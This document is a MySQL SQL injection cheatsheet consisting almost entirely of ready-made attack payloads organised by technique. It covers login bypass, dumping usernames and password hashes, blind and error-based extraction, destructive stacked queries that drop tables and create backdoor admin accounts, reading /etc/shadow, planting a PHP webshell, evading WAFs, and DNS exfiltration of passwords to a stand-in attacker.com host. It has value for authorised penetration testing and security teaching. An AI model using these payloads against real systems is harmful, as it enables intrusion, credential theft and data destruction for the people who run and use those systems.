# MySQL SQL Injection Cheatsheet

**Every MySQL injection technique I know, organized by category. For pentesting, CTFs, and learning.**

> **LEGAL WARNING:** These techniques are for authorized security testing, CTF competitions, and educational environments ONLY. Unauthorized access to computer systems is a crime. Only use these against systems you own or have explicit written permission to test.

---

## Table of Contents

1. [Authentication Bypass](#1-authentication-bypass)
2. [UNION-Based Data Extraction](#2-union-based-data-extraction)
3. [Error-Based Extraction](#3-error-based-extraction)
4. [Boolean Blind Injection](#4-boolean-blind-injection)
5. [Time-Based Blind Injection](#5-time-based-blind-injection)
6. [Stacked Queries](#6-stacked-queries)
7. [Schema & Metadata Enumeration](#7-schema--metadata-enumeration)
8. [File Read / Write](#8-file-read--write-via-sql)
9. [Privilege Escalation](#9-privilege-escalation)
10. [WAF / Filter Bypass & Evasion](#10-waf--filter-bypass--evasion)
11. [Second-Order Injection](#11-second-order-injection)
12. [Out-of-Band (OOB) Extraction](#12-out-of-band-oob-extraction)
13. [Comment & Whitespace Tricks](#13-comment--whitespace-tricks)
14. [Encoding & Obfuscation](#14-encoding--obfuscation)
15. [Subquery Techniques](#15-subquery-techniques)
16. [Advanced / Novel Techniques](#16-advanced--novel-techniques)
17. [Quick References](#17-quick-references)

---

## How SQL Injection Works

A login form might build a query like this:

```sql
SELECT * FROM users WHERE username='INPUT' AND password='INPUT'
```

If the application pastes user input directly into this query (string concatenation), an attacker can break out of the string and inject their own SQL logic. The fundamental fix is **parameterized queries** — sending user input as data, never as part of the SQL command.

---

## 1. Authentication Bypass

These payloads target login forms. Enter them in the **username** field (password can be anything).

**Difficulty:** Beginner | **MySQL-specific:** `#` comment is MySQL-only; `--` and `/**/` are universal

### Single-Quote Based

| Payload | How It Works |
|---------|-------------|
| `' OR 1=1-- -` | Closes quote, adds always-true condition, comments out password check |
| `' OR 1=1#` | Same but uses MySQL `#` comment |
| `' OR '1'='1` | Balances quotes without needing a comment |
| `' OR '1'='1'-- -` | Balanced quotes + comment |
| `' OR '1'='1'/*` | Balanced quotes + block comment |
| `'OR 1=1 OR ''='` | Multiple OR conditions, balances quotes |
| `') OR ('1'='1` | For queries with parentheses: `WHERE (username='X')` |
| `') OR ('1'='1'-- -` | Parenthesized + comment |
| `') OR '1'='1` | Closes parenthesis and quote |

### Double-Quote Based

Use these when the query uses double quotes: `WHERE username="INPUT"`

| Payload | How It Works |
|---------|-------------|
| `" OR "1"="1` | Double-quote version of OR bypass |
| `" OR "1"="1"-- -` | With comment |
| `" OR "1"="1"#` | With MySQL comment |
| `") OR ("1"="1` | Parenthesized version |
| `") OR "1"="1"-- -` | Parenthesized + comment |

### Admin-Targeted

These specifically try to log in as the `admin` user:

| Payload | How It Works |
|---------|-------------|
| `admin'-- -` | Closes the username string at "admin", comments out password check |
| `admin'#` | Same with MySQL comment |
| `admin'/*` | Same with block comment |
| `admin' OR '1'='1` | Admin + always-true fallback |
| `admin' OR '1'='1'-- -` | Admin + OR + comment |
| `admin' OR 1=1-- -` | Admin + numeric OR |
| `admin') OR ('1'='1` | Parenthesized variant |

### Minimal / Universal

| Payload | How It Works |
|---------|-------------|
| `or 1=1` | Simplest form (no quotes needed if numeric context) |
| `or 1-- -` | Truthy value + comment |
| `' or 1 or '1` | Multiple OR conditions, balances quotes |
| `" or 1 or "` | Double-quote version |

### UNION-Based Auth Bypass

Inject a fake result row with a known password hash:

```sql
' AND 1=0 UNION ALL SELECT 'admin', '81dc9bdb52d04dc20036dbd8313ed055'-- -
```

`81dc9bdb52d04dc20036dbd8313ed055` is the MD5 hash of `1234`. The injected row replaces the real user, and the password `1234` validates against the hash.

---

## 2. UNION-Based Data Extraction

UNION injection appends extra SELECT results to the original query. You must match the column count and use compatible data types.

**Difficulty:** Beginner-Intermediate | **MySQL-specific:** `GROUP_CONCAT()`, `0x` hex literals

### Step 1: Determine Column Count

**ORDER BY method** (increment until error):

```sql
' ORDER BY 1-- -     -- OK
' ORDER BY 2-- -     -- OK
' ORDER BY 3-- -     -- OK
' ORDER BY 4-- -     -- ERROR! -> 3 columns
```

**NULL method** (increment until no error):

```sql
' UNION SELECT NULL-- -
' UNION SELECT NULL,NULL-- -
' UNION SELECT NULL,NULL,NULL-- -     -- No error -> 3 columns
```

### Step 2: Find Visible Columns

```sql
' UNION SELECT 1,2,3-- -
```

Whichever numbers appear on the page are "injectable" columns.

### Step 3: Extract Data

| Goal | Payload |
|------|---------|
| **Database version** | `' UNION SELECT 1,@@version,3-- -` |
| **Current user** | `' UNION SELECT 1,user(),3-- -` |
| **Current database** | `' UNION SELECT 1,database(),3-- -` |
| **System user** | `' UNION SELECT 1,system_user(),3-- -` |
| **All databases** | `' UNION SELECT 1,GROUP_CONCAT(schema_name),3 FROM information_schema.schemata-- -` |
| **Tables in current DB** | `' UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- -` |
| **Tables in specific DB** | `' UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema='targetdb'-- -` |
| **Columns in a table** | `' UNION SELECT 1,GROUP_CONCAT(column_name),3 FROM information_schema.columns WHERE table_name='users'-- -` |
| **Columns with types** | `' UNION SELECT 1,GROUP_CONCAT(column_name,0x3a,column_type),3 FROM information_schema.columns WHERE table_name='users'-- -` |
| **Dump usernames + passwords** | `' UNION SELECT 1,GROUP_CONCAT(username,0x3a,password),3 FROM users-- -` |
| **Dump with newline separator** | `' UNION SELECT 1,GROUP_CONCAT(username,0x7c,password SEPARATOR 0x0a),3 FROM users-- -` |

### Without Quotes (Hex-Encoded Strings)

When quotes are filtered, use hex encoding:

```sql
-- 0x7573657273 = 'users' in hex
' UNION SELECT 1,GROUP_CONCAT(column_name),3 FROM information_schema.columns WHERE table_name=0x7573657273-- -
```

---

## 3. Error-Based Extraction

These force MySQL to leak data inside error messages. Requires the app to display database errors.

**Difficulty:** Intermediate | **MySQL-specific:** All functions below are MySQL-specific

### EXTRACTVALUE (MySQL 5.1+)

```sql
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))-- -
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database()),0x7e))-- -
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()),0x7e))-- -
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users'),0x7e))-- -
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(username,0x3a,password) FROM users),0x7e))-- -
```

> **Note:** EXTRACTVALUE/UPDATEXML return max ~32 characters. Use `SUBSTRING()` to paginate: `SUBSTRING(data, 1, 32)`, `SUBSTRING(data, 33, 32)`, etc.

### UPDATEXML (MySQL 5.1+)

```sql
AND UPDATEXML(1,CONCAT(0x7e,(SELECT version()),0x7e),1)-- -
AND UPDATEXML(1,CONCAT(0x7e,(SELECT database()),0x7e),1)-- -
AND UPDATEXML(1,CONCAT(0x7e,(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),0x7e),1)-- -
```

### GTID_SUBSET (MySQL 5.6+)

```sql
AND GTID_SUBSET(CONCAT('~',(SELECT version()),'~'),1337)-- -
AND GTID_SUBSET(CONCAT('~',(SELECT database()),'~'),1337)-- -
AND GTID_SUBSET(CONCAT('~',(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()),'~'),1337)-- -
```

### JSON_KEYS (MySQL 5.7+)

```sql
AND JSON_KEYS((SELECT CONVERT((SELECT CONCAT('~',(SELECT version()),'~')) USING utf8)))-- -
```

### FLOOR + RAND (Classic, All Versions)

```sql
AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -
AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT CONCAT(username,0x3a,password) FROM users LIMIT 0,1),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -
```

### EXP Overflow (MySQL 5.5.5 - 5.5.52)

```sql
AND EXP(~(SELECT * FROM (SELECT CONCAT('~',(SELECT version()),'~','x'))x))-- -
```

---

## 4. Boolean Blind Injection

Used when the app shows different responses for TRUE vs FALSE but never displays data or errors. You extract data one character at a time.

**Difficulty:** Intermediate-Advanced | **MySQL-specific:** `MID()` is MySQL-only; most else is universal

### Detection

```sql
' AND 1=1-- -     -- TRUE: normal page
' AND 1=2-- -     -- FALSE: different page (missing content, different text, etc.)
```

### Character-by-Character Extraction

**Extract database name:**

```sql
' AND SUBSTRING(database(),1,1)='a'-- -
' AND SUBSTRING(database(),2,1)='b'-- -
-- Continue until you have the full name
```

**Using ASCII codes (faster with binary search):**

```sql
' AND ASCII(SUBSTRING(database(),1,1))>96-- -     -- Is it lowercase? (a=97)
' AND ASCII(SUBSTRING(database(),1,1))>112-- -    -- Narrow down
' AND ASCII(SUBSTRING(database(),1,1))=100-- -    -- Found: 'd' (ASCII 100)
```

**Binary search pattern** (find any character in max 7 queries):

```
> 64 ? > 96 ? > 112 ? > 120 ? ... narrow to exact value
```

### Useful Blind Payloads

| Goal | Payload |
|------|---------|
| **Version char** | `' AND SUBSTRING(@@version,1,1)='8'-- -` |
| **DB name char** | `' AND ASCII(SUBSTRING(database(),1,1))>96-- -` |
| **Table name char** | `' AND SUBSTRING((SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),1,1)='u'-- -` |
| **Column name char** | `' AND SUBSTRING((SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 0,1),1,1)='i'-- -` |
| **Data value char** | `' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))>96-- -` |
| **Check FILE priv** | `' AND (SELECT file_priv FROM mysql.user WHERE user='root' LIMIT 0,1)='Y'-- -` |

### Alternative Functions

```sql
' AND ORD(MID(database(),1,1))>96-- -              -- ORD() instead of ASCII()
' AND (SELECT username FROM users LIMIT 0,1) LIKE 'a%'-- -   -- LIKE pattern
' AND (SELECT username FROM users LIMIT 0,1) REGEXP '^admin'-- -   -- Regex match
```

---

## 5. Time-Based Blind Injection

Used when there is NO visible difference in responses (completely blind). The only signal is how long the response takes.

**Difficulty:** Intermediate-Advanced | **MySQL-specific:** `SLEEP()`, `BENCHMARK()`, `IF()` syntax

### Detection

```sql
' AND SLEEP(5)-- -                    -- Page takes 5 seconds = injectable
' OR SLEEP(5)-- -                     -- OR variant
' AND (SELECT SLEEP(5))-- -           -- Subquery variant
```

### Conditional Extraction

**Using IF():**

```sql
' AND IF(1=1,SLEEP(5),0)-- -         -- TRUE: 5 sec delay
' AND IF(1=2,SLEEP(5),0)-- -         -- FALSE: instant response
```

**Extract version:**

```sql
' AND IF(SUBSTRING(@@version,1,1)='8',SLEEP(5),0)-- -
```

**Extract database name:**

```sql
' AND IF(SUBSTRING(database(),1,1)='a',SLEEP(5),0)-- -
' AND IF(ASCII(SUBSTRING(database(),1,1))>96,SLEEP(5),0)-- -
```

**Extract table names:**

```sql
' AND IF(SUBSTRING((SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),1,1)='u',SLEEP(5),0)-- -
```

**Extract data:**

```sql
' AND IF(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)='p',SLEEP(5),0)-- -
```

### Using CASE Instead of IF

```sql
' AND (SELECT CASE WHEN (1=1) THEN SLEEP(5) ELSE 0 END)-- -
```

### BENCHMARK Alternative (When SLEEP is Filtered)

```sql
' AND BENCHMARK(10000000,MD5('a'))-- -
' AND BENCHMARK(1000000,SHA1('test'))-- -
```

`BENCHMARK` repeats a function N times, causing a CPU-based delay.

### Obfuscated Time-Based

```sql
'XOR(IF(NOW()=SYSDATE(),SLEEP(5),0))OR'
'%2b(select*from(select(sleep(5)))a)%2b'
1'=sleep(5)='1
/**/xor/**/sleep(5)
or (sleep(5)+1) limit 1 --
```

---

## 6. Stacked Queries

Execute multiple SQL statements in a single injection. **Important limitation:** MySQL with PHP's standard `mysql_query()` or `mysqli::query()` does NOT support stacked queries. Works with `mysqli_multi_query()`, Python connectors, and some Java APIs.

**Difficulty:** Intermediate | **MySQL-specific:** The limitation is MySQL/PHP specific

| Payload | Effect |
|---------|--------|
| `'; DROP TABLE users;-- -` | Delete the users table |
| `'; INSERT INTO users(username,password) VALUES('hacker','hacked');-- -` | Create a backdoor account |
| `'; UPDATE users SET password='hacked' WHERE username='admin';-- -` | Change admin password |
| `'; DELETE FROM users WHERE username='guest';-- -` | Delete a user |
| `'; CREATE USER 'attacker'@'%' IDENTIFIED BY 'P@ss';-- -` | Create MySQL user |
| `'; GRANT ALL PRIVILEGES ON *.* TO 'attacker'@'%';-- -` | Grant full access |
| `; SLEEP(10)-- -` | Detection payload |

---

## 7. Schema & Metadata Enumeration

Queries to discover the database structure and server configuration.

**Difficulty:** Beginner-Intermediate | **MySQL-specific:** `@@` variables, `mysql.user` table

### System Information

| Query | Returns |
|-------|---------|
| `SELECT @@version` | MySQL version (e.g., `8.0.35`) |
| `SELECT VERSION()` | Same, function form |
| `SELECT @@hostname` | Server hostname |
| `SELECT @@datadir` | Data directory path |
| `SELECT @@basedir` | MySQL install path |
| `SELECT @@tmpdir` | Temp directory |
| `SELECT @@version_compile_os` | OS MySQL was compiled for |
| `SELECT @@version_compile_machine` | Architecture (x86_64, etc.) |
| `SELECT @@log_error` | Error log file path |

### Current Session

| Query | Returns |
|-------|---------|
| `SELECT user()` | Current user (e.g., `root@localhost`) |
| `SELECT current_user()` | Authenticated user |
| `SELECT system_user()` | System user |
| `SELECT database()` | Current database name |
| `SELECT schema()` | Same as `database()` |

### Database Discovery

```sql
-- All databases
SELECT schema_name FROM information_schema.schemata;
SELECT DISTINCT(db) FROM mysql.db;

-- All tables in a database
SELECT table_name FROM information_schema.tables WHERE table_schema='targetdb';
SELECT table_name FROM information_schema.tables WHERE table_schema=database();

-- All columns in a table
SELECT column_name, column_type FROM information_schema.columns WHERE table_name='users' AND table_schema='targetdb';

-- Full column map (all tables, all columns)
SELECT table_schema, table_name, column_name FROM information_schema.columns WHERE table_schema != 'mysql' AND table_schema != 'information_schema';
```

### User Accounts & Privileges

```sql
-- User accounts and password hashes
SELECT User, Password FROM mysql.user;                          -- MySQL < 5.7
SELECT User, authentication_string FROM mysql.user;             -- MySQL 5.7+

-- All privileges for all users
SELECT grantee, privilege_type, is_grantable FROM information_schema.user_privileges;

-- Check FILE privilege (needed for LOAD_FILE / INTO OUTFILE)
SELECT file_priv FROM mysql.user WHERE user='root';
SELECT GROUP_CONCAT(user,0x3a,file_priv) FROM mysql.user;

-- Check SUPER privilege
SELECT host, user FROM mysql.user WHERE Super_priv='Y';

-- Running processes
SELECT * FROM information_schema.processlist;
```

---

## 8. File Read / Write via SQL

**Prerequisites:** MySQL user must have `FILE` privilege. `secure_file_priv` must be empty or set to allow the target directory.

**Difficulty:** Advanced | **MySQL-specific:** `LOAD_FILE()`, `INTO OUTFILE`, `INTO DUMPFILE` are MySQL-only

### Reading Files

```sql
SELECT LOAD_FILE('/etc/passwd');
SELECT LOAD_FILE('/etc/shadow');
SELECT LOAD_FILE('/var/www/html/config.php');
SELECT LOAD_FILE('/etc/mysql/my.cnf');

-- Via UNION injection
' UNION SELECT 1,LOAD_FILE('/etc/passwd'),3-- -
```

**Bypassing quote filters with hex:**

```sql
-- 0x2f6574632f706173737764 = '/etc/passwd'
SELECT LOAD_FILE(0x2f6574632f706173737764);
```

**Bypassing with CHAR():**

```sql
-- CHAR(47,101,116,99,47,112,97,115,115,119,100) = '/etc/passwd'
SELECT LOAD_FILE(CHAR(47,101,116,99,47,112,97,115,115,119,100));
```

### Writing Files

```sql
-- Write a PHP webshell
' UNION SELECT 1,'<?php system($_GET["cmd"]); ?>',3 INTO OUTFILE '/var/www/html/shell.php'-- -

-- Using DUMPFILE (binary-safe, no formatting)
' UNION SELECT 1,'<?php system($_GET["cmd"]); ?>',3 INTO DUMPFILE '/var/www/html/shell.php'-- -

-- Hex-encoded content (avoid quote filtering)
' UNION SELECT 1,0x3c3f7068702073797374656d28245f4745545b22636d64225d293b203f3e,3 INTO OUTFILE '/var/www/html/shell.php'-- -

-- Using FIELDS TERMINATED BY
' UNION SELECT '' INTO OUTFILE '/var/www/html/shell.php' FIELDS TERMINATED BY '<?php system($_GET["cmd"]); ?>'-- -
```

### Reading Files Into a Table

```sql
CREATE TABLE foo(line BLOB);
LOAD DATA INFILE '/etc/passwd' INTO TABLE foo;
SELECT * FROM foo;
```

---

## 9. Privilege Escalation

**Difficulty:** Advanced | **MySQL-specific:** User management commands are MySQL-specific

### Enumerate Current Privileges

```sql
SELECT GROUP_CONCAT(GRANTEE,0x20,IS_GRANTABLE) FROM INFORMATION_SCHEMA.USER_PRIVILEGES;
SELECT GROUP_CONCAT(user,0x3a,file_priv) FROM mysql.user;
```

### Create Backdoor Admin (Requires Stacked Queries + Privileges)

```sql
'; CREATE USER 'attacker'@'%' IDENTIFIED BY 'P@ssw0rd';-- -
'; GRANT ALL PRIVILEGES ON *.* TO 'attacker'@'%';-- -
'; FLUSH PRIVILEGES;-- -
```

### Change Existing Password

```sql
'; SET PASSWORD FOR 'root'@'localhost' = PASSWORD('newpassword');-- -
'; ALTER USER 'root'@'localhost' IDENTIFIED BY 'newpassword';-- -     -- MySQL 5.7+
```

### Path Discovery (For File Write Exploitation)

```sql
SELECT @@datadir;           -- Where MySQL stores data
SELECT @@basedir;           -- MySQL install directory
SELECT @@tmpdir;            -- Temp directory (usually writable)
SELECT @@slave_load_tmpdir; -- Replication temp dir
```

### SQL-to-OS Escalation via Webshell

```sql
' UNION SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/webshell.php'-- -
```

Then visit: `http://target.com/webshell.php?cmd=whoami`

---

## 10. WAF / Filter Bypass & Evasion

Techniques to evade Web Application Firewalls and input filters.

**Difficulty:** Intermediate-Advanced | **MySQL-specific:** Versioned comments, backticks

### Inline Comment Bypass (Break Up Keywords)

```sql
1+un/**/ion+se/**/lect+1,2,3--
SELECT/**/password/**/FROM/**/users
```

### MySQL Versioned Comments

These comments EXECUTE their contents (MySQL-specific feature):

```sql
/*!50000UNION*//*!50000SELECT*/1,2,3-- -        -- Executes on MySQL >= 5.0
/*!80027 SELECT 1/0, */ 1 FROM tablename         -- Executes on MySQL >= 8.0.27
1+/*!50000UnIoN*/+/*!50000SeLeCt*/+1,2,3--
```

### Case Manipulation

```sql
uNIoN sELecT 1,2,3--
UnIoN/**/SeLecT/**/1,2,3--
```

### Double Keyword (For Filters That Strip Keywords Once)

```sql
1+UNunionION+SEselectLECT+1,2,3--
UNIunionON SELselectECT 1,2,3--
```

If the filter removes `union` and `select`, the remaining text becomes `UNION SELECT`.

### Whitespace Alternatives

When spaces are filtered, use:

| Encoding | Character | Example |
|----------|-----------|---------|
| `%09` | Tab | `UNION%09SELECT%091,2,3` |
| `%0a` | Newline | `UNION%0aSELECT%0a1,2,3` |
| `%0b` | Vertical tab | `UNION%0bSELECT` |
| `%0c` | Form feed | `UNION%0cSELECT` |
| `%0d` | Carriage return | `UNION%0dSELECT` |
| `%a0` | Non-breaking space | `UNION%a0SELECT` (MySQL-specific) |
| `/**/` | Comment | `UNION/**/SELECT/**/1,2,3` |
| `()` | Parentheses | `UNION(SELECT(1),(2),(3))` |

### Operator Substitution

| Original | Alternative |
|----------|-------------|
| `AND` | `&&` |
| `OR` | `\|\|` |
| `NOT` | `!` |
| `=` | `LIKE` |
| `=` | `REGEXP` |
| `=` | `RLIKE` |
| `>` | `NOT BETWEEN 0 AND X` |

### Function Substitution

| Filtered | Alternative |
|----------|-------------|
| `SUBSTRING()` | `MID()` or `SUBSTR()` |
| `ASCII()` | `ORD()` or `HEX()` or `BIN()` |
| `BENCHMARK()` | `SLEEP()` |
| `CONCAT()` | `CONCAT_WS()` |
| `SLEEP()` | `BENCHMARK(10000000,MD5('a'))` |

### JSON-Based WAF Bypass (Discovered 2022, Still Effective)

Many WAFs don't parse JSON syntax in SQL:

```sql
' OR JSON_EXTRACT('{"a":1}','$.a')=1-- -
' UNION SELECT 1,2 WHERE JSON_EXTRACT('{"a":1}','$.a')=1-- -
```

### HTTP Parameter Pollution

Split the injection across duplicate parameters:

```
?id=1;select+1&id=2,3+from+users+where+id=1--
?id=1/**/union/*&id=*/select/*&id=*/pwd/*&id=*/from/*&id=*/users
```

### HTTP Parameter Fragmentation

```
?a=1+union/*&b=*/select+1,pass/*&c=*/from+users--
```

### Scientific Notation Prefix

```sql
0e1union(select(1),(2),(3))
```

### Backticks Instead of Spaces

```sql
`table_name`FROM`information_schema`.`tables`
```

---

## 11. Second-Order Injection

The payload is stored safely first (INSERT with parameterized query), then triggers when the stored value is used unsafely in a later query.

**Difficulty:** Advanced | **MySQL-specific:** No, this is a universal concept

### How It Works

1. User registers with username: `admin'-- -`
2. The registration INSERT is parameterized, so the value is stored safely
3. Later, an admin panel does: `SELECT * FROM users WHERE username='` + stored_value + `'`
4. The stored `admin'-- -` breaks the query — injection fires

### Payloads to Store

| Payload | Effect When Triggered |
|---------|----------------------|
| `admin'-- -` | Bypasses conditions in the second query |
| `' OR '1'='1` | Returns all rows from the second query |
| `' UNION SELECT version(),2,3,'a` | Extracts data via UNION in the second query |
| `'; DROP TABLE users;-- -` | Drops table if stacked queries are supported |
| `'; UPDATE users SET password='hacked' WHERE id=1;-- -` | Changes password |

### Key Lesson

Data from your own database is NOT automatically safe. Every query that uses data — even data you stored yourself — must use parameterized statements.

---

## 12. Out-of-Band (OOB) Extraction

When there is no in-band response and time-based is too slow. Requires the MySQL server to make outbound network connections. **Primarily works on Windows.**

**Difficulty:** Advanced | **MySQL-specific:** `LOAD_FILE()` with UNC paths

### DNS Exfiltration (Windows Only)

The data is sent as a DNS subdomain lookup to an attacker-controlled domain:

```sql
SELECT LOAD_FILE(CONCAT('\\\\',(SELECT version()),'.attacker.com\\a.txt'));
SELECT LOAD_FILE(CONCAT('\\\\',(SELECT database()),'.attacker.com\\a.txt'));
SELECT LOAD_FILE(CONCAT('\\\\',(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),'.attacker.com\\a.txt'));
SELECT LOAD_FILE(CONCAT('\\\\',(SELECT password FROM users LIMIT 0,1),'.attacker.com\\a.txt'));
```

**Via UNION:**

```sql
' UNION SELECT 1,LOAD_FILE(CONCAT('\\\\',(SELECT version()),'.attacker.com\\a')),3-- -
```

**Handling special characters** (DNS can't contain them):

```sql
SELECT LOAD_FILE(CONCAT('\\\\',(SELECT HEX(password) FROM users LIMIT 0,1),'.attacker.com\\a'));
SELECT LOAD_FILE(CONCAT('\\\\',(SELECT REPLACE(password,' ','_') FROM users LIMIT 0,1),'.attacker.com\\a'));
```

### DNS Subdomain Limits

- Max 63 characters per subdomain label
- Max 127 subdomains per domain
- Max 253 characters total domain name
- Use `SUBSTRING()` to paginate long values

---

## 13. Comment & Whitespace Tricks

**Difficulty:** Beginner-Intermediate

### MySQL Comment Styles

| Syntax | Type | Notes |
|--------|------|-------|
| `#` | End-of-line | **MySQL-only** |
| `-- -` | End-of-line | Must have space after `--`. Trailing `-` is convention |
| `--+` | End-of-line | `+` becomes space when URL-decoded |
| `/*comment*/` | Inline block | Universal SQL |
| `/*!code*/` | Conditional execution | **MySQL-only** — EXECUTES the code inside |
| `/*!50000code*/` | Versioned conditional | Executes only on MySQL >= 5.0.0 |
| `;%00` | Null byte termination | Sometimes works with PHP |

### Whitespace Alternatives

```
%09  Horizontal tab
%0a  Newline (line feed)
%0b  Vertical tab
%0c  Form feed
%0d  Carriage return
%20  Space
%a0  Non-breaking space (MySQL-specific on certain charsets)
/**/ Inline comment as space substitute
```

### Examples

```sql
UNION%09SELECT%091,2,3
UNION%0aSELECT%0a1,2,3
UNION/**/SELECT/**/1,2,3
```

---

## 14. Encoding & Obfuscation

**Difficulty:** Intermediate-Advanced

### Hex Encoding (Avoid Quotes)

```sql
SELECT 0x41424344;                             -- Returns 'ABCD'
WHERE username=0x61646d696e;                   -- Compares to 'admin'
LOAD_FILE(0x2f6574632f706173737764);           -- Loads '/etc/passwd'
```

### CHAR() Encoding

```sql
SELECT CONCAT(CHAR(75),CHAR(76),CHAR(77));     -- Returns 'KLM'
WHERE table_name=CHAR(117,115,101,114,115);    -- Compares to 'users'
```

### UNHEX()

```sql
SELECT UNHEX('414243');                         -- Returns 'ABC'
```

### Hex String Literal

```sql
x'61646d696e'                                  -- Same as 'admin'
```

### Double URL Encoding

When the app URL-decodes twice:

```
%2527     -- Decodes to %27, then to '
%252f     -- Decodes to %2f, then to /
```

### Wide-Byte Injection (GBK Charset)

When the server uses GBK charset and `addslashes()`:

```
%bf%27    -- addslashes adds \, making %bf%5c%27
          -- In GBK, %bf%5c is one valid character
          -- The ' is left unescaped
```

This bypasses `addslashes()` and `magic_quotes` on GBK-encoded databases.

### Concat Obfuscation

```sql
cOnCat(0x3c3f706870...)
/**//*!12345cOnCat*/(0x3c3f706870...)
unhex(hex(/*!50000group_concat*/(0x3c3f706870...)))
```

---

## 15. Subquery Techniques

**Difficulty:** Intermediate

### Subquery in WHERE Clause

```sql
' AND (SELECT COUNT(*) FROM users)>0-- -
' AND (SELECT LENGTH(password) FROM users WHERE username='admin')>5-- -
```

### EXISTS-Based Subquery

```sql
' AND EXISTS(SELECT * FROM users WHERE username='admin')-- -
' AND NOT EXISTS(SELECT * FROM users WHERE username='nonexistent')-- -
```

### Scalar Subquery in UNION Column

```sql
' UNION SELECT 1,(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()),3-- -
```

### Error-Based Subquery

```sql
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),0x3a,FLOOR(RAND(0)*2))y FROM information_schema.tables GROUP BY y)x)-- -
```

### Nested Subquery in INSERT/UPDATE Context

```sql
' + (SELECT password FROM users WHERE username='admin') + '
```

---

## 16. Advanced / Novel Techniques

**Difficulty:** Advanced

### HANDLER Statement (When SELECT is Completely Filtered)

MySQL-specific alternative to SELECT for reading table data:

```sql
HANDLER users OPEN;
HANDLER users READ FIRST;
HANDLER users READ NEXT;
HANDLER users CLOSE;
```

### PROCEDURE ANALYSE() (MySQL < 5.7.18)

```sql
' PROCEDURE ANALYSE()-- -
```

Leaks column type information in older MySQL versions.

### Using Session Variables

```sql
SELECT @a:=(SELECT password FROM users LIMIT 0,1);
SELECT IF(@a='test',SLEEP(5),0);
```

### Bitwise Operations (Bypass `=` Filter)

```sql
' AND ASCII(SUBSTRING(database(),1,1))&1-- -
' AND 6&2-- -
```

### WEIGHT_STRING (Bypass Comparison Filters)

```sql
' AND WEIGHT_STRING(SUBSTRING(database(),1,1)) > 0x40-- -
```

### MAKE_SET and ELT Functions

```sql
SELECT MAKE_SET(1,'a','b','c');    -- Returns 'a'
SELECT ELT(1,'a','b','c');        -- Returns 'a'
SELECT ELT(1=1,SLEEP(5));         -- Conditional time delay
```

### FIND_IN_SET (Comparison Without `=`)

```sql
' AND FIND_IN_SET(SUBSTRING(database(),1,1),'a,b,c,d,e,f')-- -
```

### COALESCE / IFNULL for Conditional Logic

```sql
COALESCE(NULL,(SELECT password FROM users LIMIT 0,1));
IFNULL(NULL,(SELECT database()));
```

### ORDER BY Based Injection

When the injection point is in an ORDER BY clause:

```sql
(SELECT IF(1=1,username,password) FROM users LIMIT 0,1)
IF(1=1,1,(SELECT 1 UNION SELECT 2))
```

### HAVING / GROUP BY Error Extraction

```sql
' AND 1=1 GROUP BY CONCAT(version(),FLOOR(RAND(0)*2)) HAVING MIN(0)-- -
```

---

## 17. Quick References

### MySQL Version Detection

| Method | Payload |
|--------|---------|
| Direct | `SELECT @@version` |
| UNION | `' UNION SELECT 1,@@version,3-- -` |
| Error-based | `AND EXTRACTVALUE(1,CONCAT(0x7e,@@version,0x7e))-- -` |
| Boolean blind | `AND SUBSTRING(@@version,1,1)='8'-- -` |
| Time-based | `AND IF(SUBSTRING(@@version,1,1)='8',SLEEP(5),0)-- -` |
| Versioned comment | `SELECT /*!80000 1/0,*/ 1` (errors if MySQL >= 8.0) |

### sqlmap Tamper Scripts for MySQL WAF Bypass

| Tamper Script | What It Does |
|---------------|-------------|
| `--tamper=randomcase` | Randomize keyword casing |
| `--tamper=space2comment` | Replace spaces with `/**/` |
| `--tamper=charunicodeencode` | Unicode-encode characters |
| `--tamper=between` | Replace `>` with `BETWEEN` |
| `--tamper=equaltolike` | Replace `=` with `LIKE` |
| `--tamper=greatest` | Replace `>` with `GREATEST` |
| `--tamper=nonrecursivereplacement` | Double keywords: `UNIunionON` |
| `--tamper=randomcomments` | Insert random comments: `UN/**/ION` |
| `--tamper=space2hash` | Replace space with `#` + newline |
| `--tamper=versionedkeywords` | Wrap keywords in `/*!*/` |
| `--tamper=versionedmorekeywords` | Wrap more keywords in versioned comments |
| `--tamper=percentage` | Add `%` before each char: `%U%N%I%O%N` |

### Injection Point Identification Checklist

| Test | Payload | Expected Result |
|------|---------|-----------------|
| String input | `'` | SQL error |
| Numeric input | `1 OR 1=1` | Different response |
| Double quote | `"` | SQL error |
| Comment | `'-- -` | Error disappears |
| Boolean true | `' AND '1'='1` | Normal response |
| Boolean false | `' AND '1'='2` | Different response |
| Time-based | `' AND SLEEP(5)-- -` | 5-second delay |
| UNION column count | `' ORDER BY 1-- -` | No error (increment until error) |

### Common Mistakes to Avoid

| Mistake | Why It Fails | Fix |
|---------|-------------|-----|
| Forgetting the space after `--` | `--` without a space is not a comment | Use `-- -` or `--+` |
| Wrong column count in UNION | UNION requires matching column counts | Use ORDER BY or NULL method first |
